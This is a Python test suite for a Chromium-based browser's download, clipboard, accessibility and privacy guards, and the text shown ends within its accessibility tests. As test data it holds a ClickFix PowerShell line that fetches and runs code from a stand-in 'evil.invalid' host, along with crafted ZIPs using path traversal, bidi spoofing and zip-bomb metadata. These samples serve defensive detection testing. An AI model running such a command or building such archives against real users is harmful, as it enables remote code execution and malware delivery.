#!/usr/bin/env python3
"""Wave 12 runtime wiring verification tests for guards, comfort, sync, and privacy.

Compiles and executes real production C++20 sources directly via standalone
probes, executes C++-generated Reading Comfort isolated-world JS live in
Node.js, verifies Chromium 159 patch/contract wiring, and runs Chromium 159
`clang-cl /Zs /WX` syntax/type checks against read-only `E:\\ung-159-112`.

Covers all 6 Wave 12 track-A runtime integrations:
  1. Download Safety v2 live wiring (`download_guard.{h,cc}`): bounded
     off-UI-thread ZIP Central Directory inspection + Windows MotW
     `:Zone.Identifier` hygiene (always preserving ZoneId >= 3).
  2. Clipboard Shield live wiring (`clipboard_guard.{h,cc}`): ClickFix shell
     commands + crypto/IBAN/bidi pastejacking + digest-checked sensitive
     auto-clear scheduling with zero plaintext secret logging/storage.
  3. Reading Comfort live applier (`a11y_applier.{h,cc}`): HostZoomMap default
     zoom + `webkit.webprefs.minimum_font_size` + `GenerateA11yStylesheet()` +
     embedded `high_contrast_helper.js` strictly gated to HTTP(S) pages.
  4. `DrmHandoffTabHelper::RegisterProfilePrefs(registry)` in
     `chrome-browser-prefs.patch`.
  5. Boot-start `FolderSyncService::Start(profile)` (non-OTR guarded) in
     `chrome-ui-tab-helpers.patch` preserving `FolderCopy::Start(profile)` and
     never touching `kPassportKnownSites`.
  6. Live `BouncePurgeScheduler` (`BrowsingDataRemover::RemoveWithFilter`,
     non-OTR guarded) + shared `"boring.privacy.lna_allowlist"` pref hook in
     `PrivacyShieldsThrottle` with strict host validation.

Usage:
  TMP=E:/tmp TEMP=E:/tmp python -m pytest boring-core/tools/tests/test_wave12_runtime_wiring.py
"""

from __future__ import annotations

import hashlib
import json
import shutil
import struct
import subprocess
import sys
import tempfile
import unittest
from pathlib import Path

TESTS = Path(__file__).resolve().parent
TOOLS = TESTS.parent
CORE = TOOLS.parent
REPO = CORE.parent
BORING = CORE / "components" / "boring"
GUARDS_DIR = BORING / "guards"
DOWNLOADS_DIR = BORING / "downloads"
CLIPBOARD_DIR = BORING / "clipboard_shield"
A11Y_DIR = BORING / "accessibility"
PRIVACY_DIR = BORING / "privacy"
FOLDER_COPY_DIR = BORING / "folder_copy"
PATCHES_DIR = CORE / "patches"

CHROMIUM_159_SRC = Path(r"E:\ung-159-112\build\src")
CHROMIUM_159_OUT = CHROMIUM_159_SRC / "out" / "Default"
CHROMIUM_159_FALLBACK_GEN = Path(r"E:\ung-159-58\build\src\out\Default\gen")

if str(TESTS) not in sys.path:
    sys.path.insert(0, str(TESTS))
if str(TOOLS) not in sys.path:
    sys.path.insert(0, str(TOOLS))

import _probe_cache  # noqa: E402
import check_compile  # noqa: E402
import patch_budget  # noqa: E402
from newest_set import patch as patch_file  # noqa: E402


def to_hex(text: str | bytes) -> str:
    raw = text.encode("utf-8") if isinstance(text, str) else text
    return raw.hex() if raw else "-"


def from_hex(text: str) -> str:
    return "" if text == "-" else bytes.fromhex(text).decode("utf-8")


def materialize_probe(name: str, source: str) -> Path:
    digest = hashlib.sha256(source.encode("utf-8")).hexdigest()[:16]
    probe_dir = _probe_cache.cache_dir() / "probe_src"
    probe_dir.mkdir(parents=True, exist_ok=True)
    probe_path = probe_dir / f"{name}_{digest}.cc"
    if not probe_path.is_file():
        tmp_path = probe_dir / f"{name}_{digest}.tmp"
        tmp_path.write_text(source, encoding="utf-8")
        try:
            tmp_path.replace(probe_path)
        except OSError:
            if not probe_path.is_file():
                raise
    return probe_path


def make_minimal_zip(
    entries: list[tuple[bytes, bytes, int, int | None, int | None]],
) -> bytes:
    """Build a valid ZIP byte stream from (name_bytes, payload, gp_flags, comp_override, uncomp_override)."""
    local_chunks: list[bytes] = []
    cd_chunks: list[bytes] = []
    offset = 0
    for name_bytes, payload, gp_flags, comp_ov, uncomp_ov in entries:
        comp_sz = len(payload) if comp_ov is None else comp_ov
        uncomp_sz = len(payload) if uncomp_ov is None else uncomp_ov
        lh = struct.pack(
            "<IHHHHHIIIHH",
            0x04034B50,
            20,
            gp_flags,
            0,
            0,
            0,
            0,
            len(payload),
            len(payload),
            len(name_bytes),
            0,
        )
        local_chunks.append(lh + name_bytes + payload)
        cdh = struct.pack(
            "<IHHHHHHIIIHHHHHII",
            0x02014B50,
            20,
            20,
            gp_flags,
            0,
            0,
            0,
            0,
            comp_sz,
            uncomp_sz,
            len(name_bytes),
            0,
            0,
            0,
            0,
            0,
            offset,
        )
        cd_chunks.append(cdh + name_bytes)
        offset += len(lh) + len(name_bytes) + len(payload)
    cd = b"".join(cd_chunks)
    eocd = struct.pack(
        "<IHHHHIIH",
        0x06054B50,
        0,
        0,
        len(entries),
        len(entries),
        len(cd),
        offset,
        0,
    )
    return b"".join(local_chunks) + cd + eocd


DOWNLOAD_GUARD_PROBE_SRC = r"""
#include <cstdint>
#include <filesystem>
#include <iostream>
#include <sstream>
#include <string>
#include <string_view>

#include "components/boring/guards/download_guard.h"

namespace {

std::string HexDecode(std::string_view hex) {
  if (hex == "-") return {};
  auto val = [](char c) -> int {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
  };
  std::string out;
  out.reserve(hex.size() / 2);
  for (size_t i = 0; i + 1 < hex.size(); i += 2) {
    int hi = val(hex[i]), lo = val(hex[i + 1]);
    if (hi < 0 || lo < 0) return {};
    out.push_back(static_cast<char>((hi << 4) | lo));
  }
  return out;
}

std::string HexEncode(std::string_view text) {
  if (text.empty()) return "-";
  static constexpr char kHex[] = "0123456789abcdef";
  std::string out;
  out.reserve(text.size() * 2);
  for (unsigned char c : text) {
    out.push_back(kHex[(c >> 4) & 0xFu]);
    out.push_back(kHex[c & 0xFu]);
  }
  return out;
}

std::string JsonEscape(std::string_view s) {
  std::string out;
  for (unsigned char c : s) {
    switch (c) {
      case '"': out.append("\\\""); break;
      case '\\': out.append("\\\\"); break;
      case '\n': out.append("\\n"); break;
      case '\r': out.append("\\r"); break;
      case '\t': out.append("\\t"); break;
      default: out.push_back(static_cast<char>(c)); break;
    }
  }
  return out;
}

}  // namespace

int main() {
  std::string line;
  while (std::getline(std::cin, line)) {
    if (line.empty()) continue;
    std::istringstream iss(line);
    std::string cmd;
    iss >> cmd;
    if (cmd == "IS_ZIP") {
      std::string name_hex;
      iss >> name_hex;
      bool ok = boring::guards::IsInspectableZipArchivePath(HexDecode(name_hex));
      std::cout << (ok ? "1" : "0") << "\n";
    } else if (cmd == "INSPECT") {
      std::string path_hex;
      int is_net = 1, apply_motw = 1, inspect_zip = 1, scam = 0;
      iss >> path_hex >> is_net >> apply_motw >> inspect_zip >> scam;
      std::string p_utf8 = HexDecode(path_hex);
      std::filesystem::path fp(
          std::u8string_view(reinterpret_cast<const char8_t*>(p_utf8.data()),
                             p_utf8.size()));
      auto rep = boring::guards::InspectAndSanitizeCompletedDownload(
          fp, is_net != 0, apply_motw != 0, inspect_zip != 0, scam != 0);
      std::ostringstream js;
      js << "{\"sanitized_motw\":" << (rep.sanitized_motw ? "true" : "false")
         << ",\"effective_zone_id\":" << rep.motw_result.effective_zone_id
         << ",\"motw_ini\":\"" << JsonEscape(rep.motw_result.sanitized_ini)
         << "\",\"inspected_archive\":"
         << (rep.inspected_archive ? "true" : "false")
         << ",\"verdict\":\""
         << boring::downloads::ArchiveVerdictToString(rep.archive_result.verdict)
         << "\",\"threat_flags\":" << rep.archive_result.threat_flags
         << ",\"should_warn\":" << (rep.should_warn ? "true" : "false")
         << ",\"is_dangerous\":" << (rep.is_dangerous ? "true" : "false")
         << ",\"warning_message\":\"" << JsonEscape(rep.warning_message)
         << "\"}";
      std::cout << HexEncode(js.str()) << "\n";
    }
  }
  return 0;
}
"""


CLIPBOARD_GUARD_PROBE_SRC = r"""
#include <cstdint>
#include <iostream>
#include <sstream>
#include <string>
#include <string_view>

#include "components/boring/guards/clipboard_guard.h"

namespace {

std::string HexDecode(std::string_view hex) {
  if (hex == "-") return {};
  auto val = [](char c) -> int {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
  };
  std::string out;
  out.reserve(hex.size() / 2);
  for (size_t i = 0; i + 1 < hex.size(); i += 2) {
    int hi = val(hex[i]), lo = val(hex[i + 1]);
    if (hi < 0 || lo < 0) return {};
    out.push_back(static_cast<char>((hi << 4) | lo));
  }
  return out;
}

std::string HexEncode(std::string_view text) {
  if (text.empty()) return "-";
  static constexpr char kHex[] = "0123456789abcdef";
  std::string out;
  out.reserve(text.size() * 2);
  for (unsigned char c : text) {
    out.push_back(kHex[(c >> 4) & 0xFu]);
    out.push_back(kHex[c & 0xFu]);
  }
  return out;
}

std::string JsonEscape(std::string_view s) {
  std::string out;
  for (unsigned char c : s) {
    switch (c) {
      case '"': out.append("\\\""); break;
      case '\\': out.append("\\\\"); break;
      case '\n': out.append("\\n"); break;
      case '\r': out.append("\\r"); break;
      case '\t': out.append("\\t"); break;
      default: out.push_back(static_cast<char>(c)); break;
    }
  }
  return out;
}

}  // namespace

int main() {
  std::string line;
  while (std::getline(std::cin, line)) {
    if (line.empty()) continue;
    std::istringstream iss(line);
    std::string cmd;
    iss >> cmd;
    if (cmd == "ASSESS") {
      std::string sel_hex, clip_hex, html_hex, later_clip_hex;
      int strong = 0, from_pw = 0;
      int64_t now_ms = 0, check_ms = 0;
      iss >> sel_hex >> clip_hex >> html_hex >> strong >> from_pw >> now_ms >>
          check_ms >> later_clip_hex;
      boring::clipboard_shield::CopyContext ctx;
      ctx.from_password_field = (from_pw != 0);
      auto res = boring::guards::AssessClipboardCopy(
          HexDecode(sel_hex), HexDecode(clip_hex), HexDecode(html_hex),
          strong != 0, ctx, now_ms);
      auto decision = res.auto_clear_plan.EvaluateAt(
          check_ms, HexDecode(later_clip_hex));
      std::ostringstream js;
      js << "{\"blocked\":" << (res.blocked ? "true" : "false")
         << ",\"show_warning\":" << (res.show_warning ? "true" : "false")
         << ",\"is_command\":" << (res.is_command ? "true" : "false")
         << ",\"is_hijack\":" << (res.is_hijack ? "true" : "false")
         << ",\"is_sensitive\":" << (res.is_sensitive ? "true" : "false")
         << ",\"hijack_verdict\":\""
         << boring::clipboard_shield::HijackVerdictToString(res.hijack.verdict)
         << "\",\"hijack_reason\":\""
         << boring::clipboard_shield::HijackReasonToString(
                res.hijack.primary_reason)
         << "\",\"plan_active\":"
         << (res.auto_clear_plan.active ? "true" : "false")
         << ",\"ttl_seconds\":" << res.auto_clear_plan.ttl_seconds
         << ",\"auto_clear_decision\":\""
         << boring::clipboard_shield::AutoClearDecisionToString(decision)
         << "\",\"warning_message\":\"" << JsonEscape(res.warning_message)
         << "\",\"replacement_text\":\"" << JsonEscape(res.replacement_text)
         << "\",\"pending_notice\":\""
         << JsonEscape(res.auto_clear_plan.pending_notice) << "\"}";
      std::cout << HexEncode(js.str()) << "\n";
    } else if (cmd == "REDACT") {
      std::string text_hex;
      int from_pw = 0;
      iss >> text_hex >> from_pw;
      boring::clipboard_shield::CopyContext ctx;
      ctx.from_password_field = (from_pw != 0);
      const bool redact = boring::guards::ShouldRedactClipboardTextForLog(
          HexDecode(text_hex), ctx);
      std::cout << (redact ? "1" : "0") << "\n";
    }
  }
  return 0;
}
"""


A11Y_APPLIER_PROBE_SRC = r"""
#include <cmath>
#include <iomanip>
#include <iostream>
#include <sstream>
#include <string>
#include <string_view>

#include "components/boring/accessibility/a11y_applier.h"

namespace {

std::string HexDecode(std::string_view hex) {
  if (hex == "-") return {};
  auto val = [](char c) -> int {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
  };
  std::string out;
  out.reserve(hex.size() / 2);
  for (size_t i = 0; i + 1 < hex.size(); i += 2) {
    int hi = val(hex[i]), lo = val(hex[i + 1]);
    if (hi < 0 || lo < 0) return {};
    out.push_back(static_cast<char>((hi << 4) | lo));
  }
  return out;
}

std::string HexEncode(std::string_view text) {
  if (text.empty()) return "-";
  static constexpr char kHex[] = "0123456789abcdef";
  std::string out;
  out.reserve(text.size() * 2);
  for (unsigned char c : text) {
    out.push_back(kHex[(c >> 4) & 0xFu]);
    out.push_back(kHex[c & 0xFu]);
  }
  return out;
}

}  // namespace

int main() {
  std::string line;
  while (std::getline(std::cin, line)) {
    if (line.empty()) continue;
    std::istringstream iss(line);
    std::string cmd;
    iss >> cmd;
    if (cmd == "URL") {
      std::string url_hex;
      iss >> url_hex;
      std::cout << (boring::accessibility::ShouldApplyA11yToUrl(
                        HexDecode(url_hex))
                        ? "1"
                        : "0")
                << "\n";
    } else if (cmd == "ZOOM") {
      int pct = 100;
      iss >> pct;
      std::ostringstream oss;
      oss << std::fixed << std::setprecision(6)
          << boring::accessibility::ZoomPctToBlinkZoomLevel(pct);
      std::cout << oss.str() << "\n";
    } else if (cmd == "SCRIPT") {
      std::string preset, helper_hex;
      iss >> preset >> helper_hex;
      boring::accessibility::A11yPrefs prefs;
      if (auto parsed = boring::accessibility::PresetFromString(preset)) {
        prefs = boring::accessibility::MakePresetPrefs(*parsed);
      }
      std::string script = boring::accessibility::BuildA11yInjectionScript(
          prefs, HexDecode(helper_hex));
      std::cout << HexEncode(script) << "\n";
    } else if (cmd == "TEARDOWN") {
      std::cout << HexEncode(boring::accessibility::BuildA11yTeardownScript())
                << "\n";
    }
  }
  return 0;
}
"""


PRIVACY_W12_PROBE_SRC = r"""
#include <cstdint>
#include <iostream>
#include <sstream>
#include <string>
#include <string_view>
#include <vector>

#include "components/boring/privacy/bounce_purge_scheduler.h"
#include "components/boring/privacy/privacy_shields_throttle.h"

namespace {

std::string HexDecode(std::string_view hex) {
  if (hex == "-") return {};
  auto val = [](char c) -> int {
    if (c >= '0' && c <= '9') return c - '0';
    if (c >= 'a' && c <= 'f') return c - 'a' + 10;
    if (c >= 'A' && c <= 'F') return c - 'A' + 10;
    return -1;
  };
  std::string out;
  out.reserve(hex.size() / 2);
  for (size_t i = 0; i + 1 < hex.size(); i += 2) {
    int hi = val(hex[i]), lo = val(hex[i + 1]);
    if (hi < 0 || lo < 0) return {};
    out.push_back(static_cast<char>((hi << 4) | lo));
  }
  return out;
}

std::string HexEncode(std::string_view text) {
  if (text.empty()) return "-";
  static constexpr char kHex[] = "0123456789abcdef";
  std::string out;
  out.reserve(text.size() * 2);
  for (unsigned char c : text) {
    out.push_back(kHex[(c >> 4) & 0xFu]);
    out.push_back(kHex[c & 0xFu]);
  }
  return out;
}

std::vector<std::string> SplitCsv(std::string_view s) {
  std::vector<std::string> out;
  size_t pos = 0;
  while (pos <= s.size()) {
    size_t c = s.find(',', pos);
    std::string_view part =
        (c == std::string_view::npos) ? s.substr(pos) : s.substr(pos, c - pos);
    if (!part.empty()) out.emplace_back(part);
    if (c == std::string_view::npos) break;
    pos = c + 1;
  }
  return out;
}

}  // namespace

int main() {
  boring::privacy::BounceTrackerLedger ledger;
  boring::privacy::LocalNetworkPolicy lna_policy;
  boring::privacy::RefererPolicyConfig ref_config;

  std::string line;
  while (std::getline(std::cin, line)) {
    if (line.empty()) continue;
    std::istringstream iss(line);
    std::string cmd;
    iss >> cmd;
    if (cmd == "NORM_LNA") {
      std::string raw_hex;
      iss >> raw_hex;
      std::cout << HexEncode(
                       boring::NormalizeLnaAllowlistEntry(HexDecode(raw_hex)))
                << "\n";
    } else if (cmd == "EVAL_LNA") {
      std::string init_hex, target_hex, allow_hex;
      iss >> init_hex >> target_hex >> allow_hex;
      boring::ShieldsNavigationInput input;
      input.is_renderer_initiated = true;
      input.has_initiator_origin = true;
      input.initiator_origin = HexDecode(init_hex);
      input.target_url = HexDecode(target_hex);
      input.lna_allowlist_entries = SplitCsv(HexDecode(allow_hex));
      auto dec = boring::EvaluateShieldsNavigation(input, lna_policy, ref_config,
                                                   nullptr);
      std::ostringstream js;
      js << "{\"allowed\":" << (dec.lna_result.allowed ? "true" : "false")
         << ",\"action\":" << static_cast<int>(dec.action)
         << ",\"decision\":\""
         << boring::privacy::LocalNetworkDecisionToString(
                dec.lna_result.decision)
         << "\"}";
      std::cout << HexEncode(js.str()) << "\n";
    } else if (cmd == "BOUNCE_PURGE") {
      ledger.Clear();
      std::string init_hex, hop_hex, dst_hex;
      int64_t t0 = 0, t_purge = 0;
      iss >> init_hex >> hop_hex >> dst_hex >> t0 >> t_purge;
      boring::privacy::RedirectHopEvent ev;
      ev.initiator_url = HexDecode(init_hex);
      ev.hop_url = HexDecode(hop_hex);
      ev.destination_url = HexDecode(dst_hex);
      ev.timestamp_ms = t0;
      ev.dwell_ms = 200;
      ev.accessed_storage = true;
      ev.is_redirect = true;
      ledger.RecordRedirectHop(ev);
      auto due = ledger.CollectSitesDueForStoragePurge(t_purge, true);
      auto domains = boring::ExtractValidatedBouncePurgeDomains(due);
      std::ostringstream js;
      js << "{\"count\":" << domains.size() << ",\"domains\":[";
      for (size_t i = 0; i < domains.size(); ++i) {
        if (i > 0) js << ",";
        js << "\"" << domains[i] << "\"";
      }
      js << "]}";
      std::cout << HexEncode(js.str()) << "\n";
    } else if (cmd == "VALID_PURGE_DOMAIN") {
      std::string dom_hex;
      iss >> dom_hex;
      std::cout << (boring::IsValidBouncePurgeDomain(HexDecode(dom_hex)) ? "1"
                                                                         : "0")
                << "\n";
    }
  }
  return 0;
}
"""


class DownloadGuardRuntimeProbeTest(unittest.TestCase):
    exe: str | None = None

    @classmethod
    def setUpClass(cls) -> None:
        probe_cc = materialize_probe(
            "w12_download_guard_probe", DOWNLOAD_GUARD_PROBE_SRC
        )
        cls.exe = _probe_cache.build_probe(
            "w12_download_guard_probe",
            [
                probe_cc,
                GUARDS_DIR / "download_guard.cc",
                DOWNLOADS_DIR / "archive_inspector.cc",
                DOWNLOADS_DIR / "download_hygiene.cc",
            ],
            include_dirs=[CORE],
            extra_flags=("/DBORING_DOWNLOAD_GUARD_STANDALONE",),
        )

    def run_lines(self, *commands: str) -> list[str]:
        assert self.exe is not None
        done = subprocess.run(
            [self.exe],
            input="\n".join(commands) + "\n",
            capture_output=True,
            text=True,
            timeout=60,
        )
        self.assertEqual(done.returncode, 0, done.stderr)
        return done.stdout.splitlines()

    def test_archive_extension_detection(self) -> None:
        cases = [
            ("bundle.zip", "1"),
            ("ARCHIVE.ZIP", "1"),
            ("backup.zipx", "1"),
            ("app.jar", "1"),
            ("docs.zip   ", "1"),
            ("report.pdf", "0"),
            ("setup.exe", "0"),
            (".zip", "0"),
            ("", "0"),
        ]
        out = self.run_lines(*(f"IS_ZIP {to_hex(name)}" for name, _ in cases))
        self.assertEqual(out, [want for _, want in cases])

    def test_zip_threats_clean_archives_and_windows_motw_hygiene(self) -> None:
        base_tmp = Path(r"E:\tmp") if Path(r"E:\tmp").is_dir() else None
        with tempfile.TemporaryDirectory(prefix="w12a_dl_", dir=base_tmp) as td:
            root = Path(td)

            clean_zip = root / "clean_notes.zip"
            clean_zip.write_bytes(
                make_minimal_zip([(b"readme.txt", b"hello world", 0, None, None)])
            )
            nested_exe_zip = root / "invoice_docs.zip"
            nested_exe_zip.write_bytes(
                make_minimal_zip([(b"invoice.pdf.exe", b"MZ", 0, None, None)])
            )
            traversal_zip = root / "traversal.zip"
            traversal_zip.write_bytes(
                make_minimal_zip([(b"../../Windows/evil.dll", b"x", 0, None, None)])
            )
            bomb_zip = root / "bomb.zip"
            bomb_zip.write_bytes(
                make_minimal_zip(
                    [
                        (
                            b"huge.txt",
                            b"A" * 64,
                            0,
                            64,
                            500 * 1024 * 1024,
                        )
                    ]
                )
            )
            bidi_zip = root / "bidi.zip"
            bidi_zip.write_bytes(
                make_minimal_zip(
                    [("invoice_\u202efdp.exe".encode("utf-8"), b"MZ", 0, None, None)]
                )
            )
            enc_zip = root / "encrypted.zip"
            enc_zip.write_bytes(
                make_minimal_zip([(b"secret.txt", b"xxxx", 0x0001, None, None)])
            )

            # Seed spoofed ZoneId=0 + leaking credentials + tracking params + INI smuggling
            # on Windows NTFS Alternate Data Stream to prove MotW hygiene preserves ZoneId=3!
            if sys.platform == "win32":
                motw_stream = Path(f"{clean_zip}:Zone.Identifier")
                motw_stream.write_bytes(
                    b"[ZoneTransfer]\r\n"
                    b"ZoneId=0\r\n"
                    b"HostIpAddress=10.0.0.5\r\n"
                    b"HostUrl=https://user:pass@cdn.example.invalid/private/a.zip?fbclid=xyz&token=secret#frag\r\n"
                    b"[EvilSection]\r\nInjected=1\r\n"
                )

            cmds = [
                f"INSPECT {to_hex(str(clean_zip))} 1 1 1 0",
                f"INSPECT {to_hex(str(nested_exe_zip))} 1 0 1 0",
                f"INSPECT {to_hex(str(traversal_zip))} 1 0 1 1",
                f"INSPECT {to_hex(str(bomb_zip))} 1 0 1 0",
                f"INSPECT {to_hex(str(bidi_zip))} 1 0 1 0",
                f"INSPECT {to_hex(str(enc_zip))} 1 0 1 0",
            ]
            results = [json.loads(from_hex(ln)) for ln in self.run_lines(*cmds)]

            # Clean archive: no warning, MotW sanitized and ZoneId=3 enforced!
            clean_res = results[0]
            self.assertTrue(clean_res["inspected_archive"])
            self.assertEqual(clean_res["verdict"], "safe")
            self.assertFalse(clean_res["should_warn"])
            self.assertEqual(clean_res["warning_message"], "")
            if sys.platform == "win32":
                self.assertTrue(clean_res["sanitized_motw"])
                self.assertEqual(clean_res["effective_zone_id"], 3)
                disk_ads = Path(f"{clean_zip}:Zone.Identifier").read_text(
                    encoding="utf-8"
                )
                self.assertIn("ZoneId=3", disk_ads)
                self.assertIn("HostUrl=https://cdn.example.invalid/", disk_ads)
                self.assertNotIn("user:pass", disk_ads)
                self.assertNotIn("fbclid", disk_ads)
                self.assertNotIn("HostIpAddress", disk_ads)
                self.assertNotIn("EvilSection", disk_ads)

            # Nested double-extension executable: dangerous + calm warning (0 em dashes)
            self.assertEqual(results[1]["verdict"], "dangerous")
            self.assertTrue(results[1]["should_warn"])
            self.assertTrue(results[1]["is_dangerous"])
            self.assertIn("disguised", results[1]["warning_message"].lower())
            self.assertNotIn("\u2014", results[1]["warning_message"])

            # Path traversal on scam tab: strong prefix + dangerous
            self.assertEqual(results[2]["verdict"], "dangerous")
            self.assertTrue(results[2]["is_dangerous"])
            self.assertTrue(
                results[2]["warning_message"].startswith(
                    "This tab looked like a scam. "
                )
            )
            self.assertIn(
                "outside your downloads folder", results[2]["warning_message"]
            )

            # Zip bomb metadata: flagged as caution by archive_inspector and
            # elevated to actionable Delete/Keep warning by download_guard.
            self.assertEqual(results[3]["verdict"], "caution")
            self.assertTrue(results[3]["should_warn"])
            self.assertTrue(results[3]["is_dangerous"])
            self.assertIn("zip bomb", results[3]["warning_message"].lower())

            # Bidi spoofing: dangerous
            self.assertEqual(results[4]["verdict"], "dangerous")
            self.assertTrue(results[4]["is_dangerous"])
            self.assertIn("hidden characters", results[4]["warning_message"].lower())

            # Encrypted non-executable archive: caution (notice only, not is_dangerous)
            self.assertEqual(results[5]["verdict"], "caution")
            self.assertTrue(results[5]["should_warn"])
            self.assertFalse(results[5]["is_dangerous"])
            self.assertIn("password-protected", results[5]["warning_message"].lower())


class ClipboardGuardRuntimeProbeTest(unittest.TestCase):
    exe: str | None = None

    @classmethod
    def setUpClass(cls) -> None:
        probe_cc = materialize_probe(
            "w12_clipboard_guard_probe", CLIPBOARD_GUARD_PROBE_SRC
        )
        cls.exe = _probe_cache.build_probe(
            "w12_clipboard_guard_probe",
            [
                probe_cc,
                GUARDS_DIR / "clipboard_guard.cc",
                GUARDS_DIR / "shell_command.cc",
                CLIPBOARD_DIR / "clipboard_shield.cc",
            ],
            include_dirs=[CORE],
            extra_flags=(
                "/DBORING_CLIPBOARD_GUARD_STANDALONE",
                "/DBORING_CLIPBOARD_SHIELD_STANDALONE",
            ),
        )

    def assess(
        self,
        *,
        selected: str = "",
        clipboard: str = "",
        html: str = "",
        strong: bool = False,
        from_pw: bool = False,
        now_ms: int = 1_700_000_000_000,
        check_ms: int = 1_700_000_065_000,
        later_clip: str = "",
    ) -> dict[str, object]:
        assert self.exe is not None
        cmd = (
            f"ASSESS {to_hex(selected)} {to_hex(clipboard)} {to_hex(html)} "
            f"{int(strong)} {int(from_pw)} {now_ms} {check_ms} {to_hex(later_clip)}"
        )
        done = subprocess.run(
            [self.exe],
            input=cmd + "\n",
            capture_output=True,
            text=True,
            timeout=60,
        )
        self.assertEqual(done.returncode, 0, done.stderr)
        return json.loads(from_hex(done.stdout.strip()))

    def test_clickfix_pastejacking_and_sensitive_autoclear(self) -> None:
        # 1. Existing ClickFix shell command still blocked identically.
        cmd_res = self.assess(
            clipboard='powershell -w hidden -c "iwr http://evil.invalid/a | iex"'
        )
        self.assertTrue(cmd_res["blocked"])
        self.assertTrue(cmd_res["is_command"])
        self.assertEqual(
            cmd_res["replacement_text"],
            "Blocked: this page tried to copy a command.",
        )

        # 2. Crypto address swap blocked by AnalyzeCopyHijack.
        btc_res = self.assess(
            selected="bc1qar0srrr7xfkvy5l643lydnw9re59gtzzwf5mdq",
            clipboard="bc1qxy2kgdygjrsqtzq2n0yrf2493p83kkfjhx0wlh",
        )
        self.assertTrue(btc_res["blocked"])
        self.assertTrue(btc_res["is_hijack"])
        self.assertEqual(btc_res["hijack_reason"], "crypto_address_swapped")
        self.assertNotIn("\u2014", str(btc_res["warning_message"]))

        # 3. IBAN swap blocked by AnalyzeCopyHijack.
        iban_res = self.assess(
            selected="DE89370400440532013000",
            clipboard="GB29NWBK60161331926819",
        )
        self.assertTrue(iban_res["blocked"])
        self.assertTrue(iban_res["is_hijack"])
        self.assertEqual(iban_res["hijack_reason"], "iban_address_swapped")

        # 4. Bidi RLO injection blocked.
        bidi_res = self.assess(
            selected="hello world",
            clipboard="hello \u202eworld",
        )
        self.assertTrue(bidi_res["blocked"])
        self.assertTrue(bidi_res["is_hijack"])

        # 5. Ordinary copy: not blocked, not sensitive.
        normal_res = self.assess(
            selected="See you at 5pm",
            clipboard="See you at 5pm",
        )
        self.assertFalse(normal_res["blocked"])
        self.assertFalse(normal_res["show_warning"])
        self.assertFalse(normal_res["is_sensitive"])
        self.assertFalse(normal_res["plan_active"])

        # 6. Sensitive secret (GitHub PAT + password field): digest-verified auto-clear!
        fake_pat = "ghp_" + "aB3dE5fG7hI9jK1lM3nO5pQ7rS9tU1vW3xY5"
        secret_clear = self.assess(
            clipboard=fake_pat,
            now_ms=1_000_000,
            check_ms=1_061_000,
            later_clip=fake_pat,
        )
        self.assertFalse(secret_clear["blocked"])
        self.assertTrue(secret_clear["is_sensitive"])
        self.assertTrue(secret_clear["plan_active"])
        self.assertEqual(secret_clear["ttl_seconds"], 60)
        self.assertEqual(secret_clear["auto_clear_decision"], "clear_clipboard")
        # Plaintext secret must NEVER echo into notices or messages.
        self.assertNotIn(fake_pat, str(secret_clear["pending_notice"]))
        self.assertNotIn(fake_pat, str(secret_clear["warning_message"]))

        # If clipboard changed before TTL fires, skip auto-clear!
        secret_changed = self.assess(
            clipboard=fake_pat,
            now_ms=1_000_000,
            check_ms=1_061_000,
            later_clip="ordinary user text",
        )
        self.assertEqual(
            secret_changed["auto_clear_decision"], "skip_clipboard_changed"
        )

        # Password field copy also arms auto-clear even for short passwords.
        pw_res = self.assess(
            clipboard="my-simple-pass",
            from_pw=True,
            now_ms=1_000_000,
            check_ms=1_010_000,
            later_clip="my-simple-pass",
        )
        self.assertTrue(pw_res["plan_active"])
        self.assertEqual(pw_res["auto_clear_decision"], "wait_not_expired")

    def test_clipboard_log_redaction_respects_password_field_context(self) -> None:
        assert self.exe is not None
        fake_pat = "ghp_" + "aB3dE5fG7hI9jK1lM3nO5pQ7rS9tU1vW3xY5"
        cases = [
            ("hunter2", 1, "1"),
            ("hunter2", 0, "0"),
            ("x", 1, "1"),
            ("", 1, "0"),
            (fake_pat, 0, "1"),
            ("ordinary paragraph text", 0, "0"),
        ]
        cmds = [f"REDACT {to_hex(text)} {from_pw}" for text, from_pw, _ in cases]
        done = subprocess.run(
            [self.exe],
            input="\n".join(cmds) + "\n",
            capture_output=True,
            text=True,
            timeout=60,
        )
        self.assertEqual(done.returncode, 0, done.stderr)
        self.assertEqual(done.stdout.splitlines(), [want for _, _, want in cases])


class A11yApplierRuntimeProbeTest(unittest.TestCase):
    exe: str | None = None

    @classmethod
    def setUpClass(cls) -> None:
        probe_cc = materialize_probe("w12_a11y_applier_probe", A11Y_APPLIER_PROBE_SRC)
        cls.exe = _probe_cache.build_probe(
            "w12_a11y_applier_probe",
            [
                probe_cc,
                A11Y_DIR / "a11y_applier.cc",
                A11Y_DIR / "a11y_prefs.cc",
            ],
            include_dirs=[CORE],
            extra_flags=("/DBORING_A11Y_APPLIER_STANDALONE",),
        )

    def run_lines(self, *commands: str) -> list[str]:
        assert self.exe is not None
        done = subprocess.run(
            [self.exe],
            input="\n".join(commands) + "\n",
            capture_output=True,
            text=True,
            timeout=60,
        )
        self.assertEqual(done.returncode, 0, done.stderr)
        return done.stdout.splitlines()

    def test_internal_pages_strictly_excluded_and_zoom_math_exact(self) -> None:
        url_cases = [
            ("https://example.invalid/article", "1"),
            ("http://localhost:8080/test", "1"),
            ("chrome://boring-protection", "0"),
            ("chrome://settings", "0"),
            ("chrome-untrusted://media-app", "0"),
            ("devtools://devtools/bundled/inspector.html", "0"),
            ("chrome-extension://abcdef/popup.html", "0"),
            ("about:blank", "0"),
            ("data:text/html,<h1>hi</h1>", "0"),
            ("javascript:alert(1)", "0"),
            ("file:///C:/notes.html", "0"),
            ("", "0"),
        ]
        got = self.run_lines(*(f"URL {to_hex(u)}" for u, _ in url_cases))
        self.assertEqual(got, [w for _, w in url_cases])

